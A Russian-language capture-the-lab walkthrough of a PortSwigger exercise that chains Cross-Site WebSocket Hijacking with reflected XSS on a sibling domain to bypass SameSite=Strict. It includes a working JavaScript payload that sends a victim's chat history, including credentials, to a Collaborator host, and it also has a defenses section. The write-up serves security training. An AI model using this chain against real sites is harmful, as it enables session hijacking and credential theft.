# 001_ru_samesite_strict_bypass_via_sibling_domain.md

# 📘 PortSwigger Lab: SameSite Strict bypass via sibling domain

<a id="top"></a>

> 🔗 **Лабораторная работа:** https://portswigger.net/web-security/learning-paths/csrf/csrf-bypassing-samesite-restrictions-via-vulnerable-sibling-domains/csrf/bypassing-samesite-restrictions/lab-samesite-strict-bypass-via-sibling-domain  
> 🎯 **Тема:** CSRF — Cross-Site WebSocket Hijacking (CSWSH) + обход SameSite=Strict через XSS на sibling-домене  
> 🧪 **Уровень:** Practitioner  
> ✅ **Статус:** Solved  
> 🛠 **Инструменты:** Burp Suite (Proxy, WebSockets history, Collaborator, Repeater), Exploit Server, встроенный Chromium-браузер Burp  
> 🔑 **Учётные данные:** `wiener:peter` (свой аккаунт; креды жертвы извлекаются в ходе атаки)

---

## 📑 Содержание
- [001\_ru\_samesite\_strict\_bypass\_via\_sibling\_domain.md](#001_ru_samesite_strict_bypass_via_sibling_domainmd)
- [📘 PortSwigger Lab: SameSite Strict bypass via sibling domain](#-portswigger-lab-samesite-strict-bypass-via-sibling-domain)
  - [📑 Содержание](#-содержание)
  - [🎯 Цель](#-цель)
  - [🧠 Краткая теория](#-краткая-теория)
  - [🧩 Ключевая идея](#-ключевая-идея)
  - [🗺 Схема атаки](#-схема-атаки)
  - [🔍 Шаг 1 — Изучение live chat функционала](#-шаг-1--изучение-live-chat-функционала)
  - [🔍 Шаг 2 — Подтверждение уязвимости CSWSH](#-шаг-2--подтверждение-уязвимости-cswsh)
  - [\`\` 🔍 Шаг 3 — Диагностика блока SameSite=Strict](#--шаг-3--диагностика-блока-samesitestrict)
  - [🔍 Шаг 4 — Поиск уязвимости на sibling-домене](#-шаг-4--поиск-уязвимости-на-sibling-домене)
  - [🔍 Шаг 5 — Проверка same-site контекста sibling-домена](#-шаг-5--проверка-same-site-контекста-sibling-домена)
  - [🔍 Шаг 6 — Обход SameSite через XSS-гаджет](#-шаг-6--обход-samesite-через-xss-гаджет)
  - [🔍 Шаг 7 — Доставка цепочки эксплойтов жертве](#-шаг-7--доставка-цепочки-эксплойтов-жертве)
  - [📨 Примеры запросов](#-примеры-запросов)
  - [📥 Пример результата](#-пример-результата)
  - [🧾 Полная цепочка атаки](#-полная-цепочка-атаки)
  - [🔬 Почему атака сработала](#-почему-атака-сработала)
  - [🧠 Как думать как пентестер](#-как-думать-как-пентестер)
  - [❌ Типичные ошибки](#-типичные-ошибки)
  - [🛡 Защита](#-защита)
  - [✅ Чек-лист](#-чек-лист)
  - [🧾 Итог](#-итог)

---

<a id="goal"></a>
## 🎯 Цель
Функция live chat уязвима к **Cross-Site WebSocket Hijacking (CSWSH)**. Сессионная cookie устанавливается с `SameSite=Strict`, блокирующим cookie в кросс-сайтовых запросах. Задача:

1. Использовать exploit server для CSWSH-атаки, извлекающей историю чата жертвы на дефолтный Burp Collaborator.
2. История чата содержит логин и пароль жертвы в открытом виде.
3. Залогиниться в аккаунт жертвы — лаба решена.

<a id="theory"></a>
## 🧠 Краткая теория
**Cross-Site WebSocket Hijacking (CSWSH)** эксплуатирует тот факт, что WebSocket-хендшейк — обычный HTTP GET: браузер автоматически прикладывает cookie, а протокол WebSocket не имеет встроенной принудительной проверки origin. Если сервер не валидирует заголовок `Origin`, страница атакующего может открыть WebSocket к цели и читать данные с сессией жертвы.

**SameSite=Strict** блокирует сессионную cookie в кросс-сайтовых запросах, что обычно убивает CSWSH: хендшейк уходит без cookie, и атакующий получает только анонимную сессию.

**Sibling-домены** разделяют один registrable domain (например, `cms-LAB-ID.web-security-academy.net` и `LAB-ID.web-security-academy.net`). Для SameSite cookie, установленная для registrable domain, валидна на **всех sibling-субдоменах** — запрос с одного субдомена на другой является **same-site**. Если на sibling-домене есть flaw, позволяющая инъекцию скрипта (reflected XSS) инициирующая запросы к основному сайту, браузер считает эти запросы same-site и прикладывает все cookie — **SameSite=Strict полностью обходится**.

<a id="idea"></a>
## 🧩 Ключевая идея
Цепочка из четырёх слабостей:

1. **CSWSH:** WebSocket-хендшейк `GET /chat` не содержит непредсказуемых токенов; отправка `READY` заставляет сервер выдать всю историю чата.
2. **SameSite=Strict** блокирует сессионную cookie в кросс-сайтовом хендшейке — наивный CSWSH-пейлоад получает только анонимную сессию.
3. **Sibling-домен `cms-LAB-ID...`** утекает через заголовок `Access-Control-Allow-Origin`, содержит reflected XSS в параметре `username` формы логина и работает через GET.
4. **Same-site контекст:** поскольку sibling-домен принадлежит тому же сайту, инициированный XSS-ом WebSocket-хендшейк к основному домену несёт сессионную cookie жертвы — Strict не применяется.

Экфильтрация: XSS на sibling-домене запускает CSWSH-пейлоад → история чата (с кредами) → POST на Burp Collaborator.

<a id="attack-scheme"></a>
## 🗺 Схема атаки
1. **Разведка:** Отправка сообщений в чат; осмотр WebSocket-хендшейка `GET /chat` — нет непредсказуемых токенов.
2. **Поведение:** Обновление страницы чата отправляет `READY` → сервер отвечает всей историей чата.
3. **PoC:** CSWSH-скрипт на exploit server извлекает данные `onmessage` в Collaborator → работает, но только анонимная (пустая) история: cookie не отправилась.
4. **Диагноз:** Ответ хендшейка показывает `SameSite=Strict` → кросс-сайтовый хендшейк без cookie.
5. **Sibling-домен:** `Access-Control-Allow-Origin` раскрывает `cms-LAB-ID...`; его логин-форма отражает `username` → reflected XSS; работает через GET.
6. **Цепочка:** URL-кодирование CSWSH-пейлоада → инъекция через `document.location` на `cms-.../login?username=...` → XSS запускает WebSocket-экфильтрацию same-site.
7. **Доставка:** Эксплойт жертве → Collaborator получает историю чата жертвы с кредами → логин под жертвой → решено.

<a id="step1"></a>
## 🔍 Шаг 1 — Изучение live chat функционала
В браузере Burp открыл live chat и отправил несколько сообщений. В Proxy > HTTP history нашёл WebSocket-хендшейк — последний `GET /chat` запрос:

```http
GET /chat HTTP/1.1
Host: LAB-ID.web-security-academy.net
Cookie: session=SESSION_WIENER
Connection: Upgrade
Upgrade: websocket
```

**Нет CSRF-токена или других непредсказуемых параметров** — потенциальный CSWSH, если удастся обойти SameSite-ограничения.

Обновил страницу live chat. В Proxy > **WebSockets history** увидел: при обновлении браузер отправляет `READY`, и сервер отвечает **всей историей чата** — данные, которые нужно извлечь.

<a id="step2"></a>
## 🔍 Шаг 2 — Подтверждение уязвимости CSWSH
В Burp открыл вкладку **Collaborator** и нажал **Copy to clipboard** — получил свежий payload.

На exploit server собрал CSWSH proof of concept:

```html
<script>
    var ws = new WebSocket('wss://LAB-ID.web-security-academy.net/chat');
    ws.onopen = function() {
        ws.send("READY");
    };
    ws.onmessage = function(event) {
        fetch('https://COLLABORATOR-PAYLOAD.oastify.com`      7; no-cors', {method: 'POST', mode: 'no-cors', body: event.data});
    };
</script>
```

- Открывает WebSocket к `/chat` цели с origin exploit server'а.
- Отправляет `READY` при подключении → триггерит полный дамп истории чата.
- Каждое входящее сообщение POST-ится в Collaborator (`mode: 'no-cors'` избегает проблем с CORS preflight).

Сохранил и просмотрел эксплойт. В Collaborator нажал **Poll now** → получил HTTP-взаимодействие → WebSocket-соединение открылось, данные потекли наружу.

<a id="step3"></a>
## `` 🔍 Шаг 3 — Диагностика блока SameSite=Strict
PoC сработал, но извлёк только историю **новой (анонимной) сессии** — бесполезно. Проверил хендшейк, инициированный скриптом (последний `GET /chat` в HTTP history):

- **Сессионная cookie НЕ отправилась** с запросом.
- В ответе хендшейка сессионная cookie ставится с **явным `SameSite=Strict`**:

```http
Set-Cookie: session=...; SameSite=Strict
```

*Вывод: кросс-сайтовые хендшейки уходят без cookie. CSWSH нужно запускать из same-site контекста.*

<a id="step4"></a>
## 🔍 Шаг 4 — Поиск уязвимости на sibling-домене
Изучил proxy history: ответы на запросы ресурсов вроде скриптов и картинок содержат заголовок **`Access-Control-Allow-Origin`**, раскрывающий sibling-домен:

```
https://cms-LAB-ID.web-security-academy.net
```

Открыл этот URL в браузере → обнаружил дополнительную **форму логина**.

Отправил произвольные креды → username отражается в ответе внутри сообщения "Invalid username".

Инъецировал XSS-пейлоад через параметр `username`:

```
<script>alert(1)</script>
```

**Результат:** `alert(1)` сработал — жизнеспособный вектор reflected XSS.

Отправил `POST /login` с XSS-пейлоадом в Repeater → правый клик → **Change request method** → GET вернул то же отражение.

Правый клик → **Copy URL**, открыл полученный GET-URL в браузере → XSS снова сработал.

```
https://cms-LAB-ID.web-security-academy.net/login?username=<script>alert(1)</script>&password=anything
```

<a id="step5"></a>
## 🔍 Шаг 5 — Проверка same-site контекста sibling-домена
Sibling-домен `cms-LAB-ID.web-security-academy.net` разделяет registrable domain с основным сайтом. Поэтому запрос, инициированный с sibling-домена к основному домену, — **same-site запрос**: браузер прикладывает все cookie сайта независимо от `SameSite=Strict`.

*Вывод: reflected XSS на sibling-домене может запустить CSWSH-атаку без SameSite-смягчения.*

<a id="step6"></a>
## 🔍 Шаг 6 — Обход SameSite через XSS-гаджет
Пересобрал CSWSH-скрипт и **полностью URL-кодировал пейлоад**, затем встроил его как параметр `username` login-endpoint'а sibling-домена:

```html
<script>
    document.location = "https://cms-LAB-ID.web-security-academy.net/login?username=URL-ENCODED-CSWSH-SCRIPT&password=anything";
</script>
```

Сохранил и просмотрел эксплойт на себе. В Collaborator нажал **Poll now** → получил **множество новых взаимодействий, содержащих всю историю чата**.

Проверил хендшейк, инициированный скриптом (последний `GET /chat` в HTTP history): запрос **содержал сессионную cookie** — инициированный с sibling-домена, браузер счёл его same-site запросом.

<a id="step7"></a>
## 🔍 Шаг 7 — Доставка цепочки эксплойтов жертве
Доставил эксплойт жертве. В Collaborator нажал **Poll now** → получил несколько новых взаимодействий. Изучил HTTP-взаимодействия:

- Они содержали **историю чата жертвы**.
- Сообщение внутри содержало **username и password жертвы в открытом виде**.

Использовал полученные креды для логина в аккаунт жертвы → лаба решена.

<a id="requests"></a>
## 📨 Примеры запросов
**WebSocket-хендшейк (легитимный)**
```http
GET /chat HTTP/1.1
Host: LAB-ID.web-security-academy.net
Cookie: session=SESSION_WIENER
Connection: Upgrade
Upgrade: websocket
```

**XSS на sibling-домене (GET через смену метода)**
```http
GET /login?username=<script>alert(1)</script>&password=anything HTTP/1.1
Host: cms-LAB-ID.web-security-academy.net
```

**Запуск цепочки с exploit server**
```http
GET /login?username=%3Cscript%3Evar%20ws%20%3D%20new%20WebSocket%28%27wss%3A%2F%2FLAB-ID.web-security-academy.net%2Fchat%27%29%3B...&password=anything HTTP/1.1
Host: cms-LAB-ID.web-security-academy.net
```

**Cookie-carrying CSWSH-хендшейк (из sibling-XSS)**
```http
GET /chat HTTP/1.1
Host: LAB-ID.web-security-academy.net
Cookie: session=SESSION_VICTIM
Connection: Upgrade
Upgrade: websocket
```

<a id="response"></a>
## 📥 Пример результата
**Разведка**
- WebSocket-хендшейк `GET /chat` без непредсказуемых токенов → кандидат на CSWSH.
- Обновление чата → `READY` → полный дамп истории от сервера.

**Наивный CSWSH PoC**
- Collaborator получает данные, но хендшейк без сессионной cookie → только анонимная история.

**Диагноз**
- `Set-Cookie: session=...; SameSite=Strict` → кросс-сайтовые хендшейки без cookie.

**Обнаружение sibling-домена**
- `Access-Control-Allow-Origin: https://cms-LAB-ID.web-security-academy.net` → sibling-домен раскрыт.
- `username` отражается в "Invalid username" → reflected XSS подтверждён через `alert(1)`.
- Работает через GET → drivable из URL.

**Цепной эксплойт**
- Хендшейк из sibling-XSS несёт сессионную cookie → полная история чата извлечена.
- Взаимодействия Collaborator содержат креды жертвы в открытом виде → логин под жертвой → решено.

<a id="attack-chain"></a>
## 🧾 Полная цепочка атаки
1. Разведка: хендшейк `GET /chat` — нет токенов; `READY` → полный дамп истории.
2. CSWSH PoC на exploit server → извлекает только анонимную историю (cookie заблокирована Strict).
3. Диагноз: `SameSite=Strict` на сессионной cookie.
4. Обнаружение sibling `cms-LAB-ID...` через `Access-Control-Allow-Origin`.
5. Reflected XSS в `username` на sibling-домене; работает через GET.
6. Эксплойт: `document.location` → `cms-.../login?username=<URL-кодированный CSWSH-пейлоад>&password=anything`.
7. XSS запускает CSWSH same-site → хендшейк несёт сессионную cookie → история извлечена в Collaborator.
8. Deliver to victim → Collaborator получает креды жертвы → логин под жертвой → **Solved**.

<a id="breakdown"></a>
## 🔬 Почему атака сработала
- **CSWSH:** WebSocket-хендшейк — обычный GET с авто-прикладыванием cookie; нет валидации Origin, нет токенов.
- **READY-дамп:** простое клиентское сообщение заставляет сервер отправить всю историю чата — ценные данные в один шаг.
- **SameSite=Strict блокирует наивную атаку:** кросс-сайтовые хендшейки без cookie — защита работает, и указывает, что нужно: same-site launchpad.
- **Sibling-домен = тот же сайт:** SameSite скоупится на registrable domain; любой субдомен — «за забором».
- **Reflected XSS на sibling:** инъекция скрипта там исполняется с возможностью инициировать запросы, которые браузер считает same-site → cookie прикладываются → CSWSH успешен.

<a id="pentester"></a>
## 🧠 Как думать как пентестер
1. **SameSite=Strict ≠ иммунитет:** охотись за same-site launchpads — sibling-домены, XSS на том же registrable domain, on-site гаджеты.
2. **Читай заголовки ответов:** `Access-Control-Allow-Origin` часто раскрывает sibling/внутренние домены, достойные проверки.
3. **Sibling-домены — часть атакуемой поверхности:** перечисляй субдомены цели и тестируй каждый на injection-flaws.
4. **Соединяй примитивы:** XSS отдельно или CSWSH отдельно могут быть нейтрализованы; вместе они обходят строгие cookie-политики.
5. **Collaborator — канал экфильтрации:** no-cors POST достаточно — не нужно читать ответ.

<a id="mistakes"></a>
## ❌ Типичные ошибки
- **Только наивный CSWSH:** без sibling-domain XSS хендшейк уходит без cookie и извлекается лишь анонимная история — лаба не решится.
- **Забыто сообщение READY:** без `ws.send("READY")` сервер не выдаст историю — извлекать нечего.
- **Не URL-кодирован пейлоад:** CSWSH-скрипт должен быть **полностью** URL-кодирован перед помещением в параметр `username` — сырые символы ломают структуру URL/параметров.
- **Тест XSS только через POST:** ланчер цепочки использует `document.location` — это GET — подтверди, что XSS работает через GET (смена метода в Repeater) перед цепочкой.
- **Редкий Poll now:** данные приходят со временем; нажимай **Poll now** после каждого этапа, чтобы увидеть взаимодействия.
- **Поиск сессионной cookie жертвы в не том хендшейке:** подтверди, что cookie несёт хендшейк, **инициированный цепным пейлоадом** (последний `GET /chat`) — предыдущие от собственного браузинга не считаются.

<a id="defense"></a>
## 🛡 Защита
- **Валидировать заголовок Origin на WebSocket-хендшейке** — отклонять хендшейки с неожиданных origin; это убивает CSWSH независимо от cookie.
- **Добавить CSRF-защиту к хендшейку** — токены в handshake-запросе/URL или challenge в протоколе WebSocket.
- **Считать sibling-домены частью атакуемой поверхности:** исправить reflected XSS на `cms-...` и ужесточить его до стандарта основного сайта.
- **Скоупить сессионные cookie на точный субдомен** (атрибут `Domain` без чрезмерно широкого скоупа), где возможно, хотя SameSite сам скоупится на registrable domain.
- **SameSite=Strict** — сохранить, но никогда не как единственную защиту.
- **Не отправлять креды в сообщениях чата** — как минимум избегать plaintext-секретов в истории чата; извлечённые данные были чувствительными.

<a id="checklist"></a>
## ✅ Чек-лист
- [ ] Изучен WebSocket-хендшейк live chat — нет непредсказуемых токенов
- [ ] Подтверждено: refresh → READY → полный дамп истории
- [ ] Собран CSWSH PoC с экфильтрацией в Collaborator
- [ ] Диагноз: хендшейк без сессионной cookie; `SameSite=Strict` подтверждён
- [ ] Найден sibling-домен через Access-Control-Allow-Origin
- [ ] Подтверждён reflected XSS в `username` на sibling-домене (работает через GET)
- [ ] Собрана цепочка: document.location → cms-.../login?username=<URL-кодированный CSWSH-пейлоад>
- [ ] Подтверждено: цепной хендшейк несёт сессионную cookie
- [ ] Collaborator получил полную историю чата
- [ ] Deliver to victim → креды получены → логин под жертвой
- [ ] Статус: **Solved**

<a id="conclusion"></a>
## 🧾 Итог
Лаба демонстрирует, что SameSite=Strict защищает только точный сайт-контекст — а sibling-субдомены находятся **внутри** этого контекста. Reflected XSS на sibling CMS-домене перезапустил CSWSH-хендшейк из same-site origin, поэтому браузер приложил сессионную cookie жертвы, и атакующий извлёк историю чата с кредами в открытом виде. Ключевые уроки: (1) механизмы защиты нужно оценивать по всему registrable domain, а не только по основному приложению; (2) CSWSH побеждается не SameSite, а валидацией Origin на WebSocket-хендшейке; (3) minor-flaws на «неважных» sibling-доменах могут обойти самые строгие cookie-политики основного сайта.

⬆ [Вернуться к началу](#top)
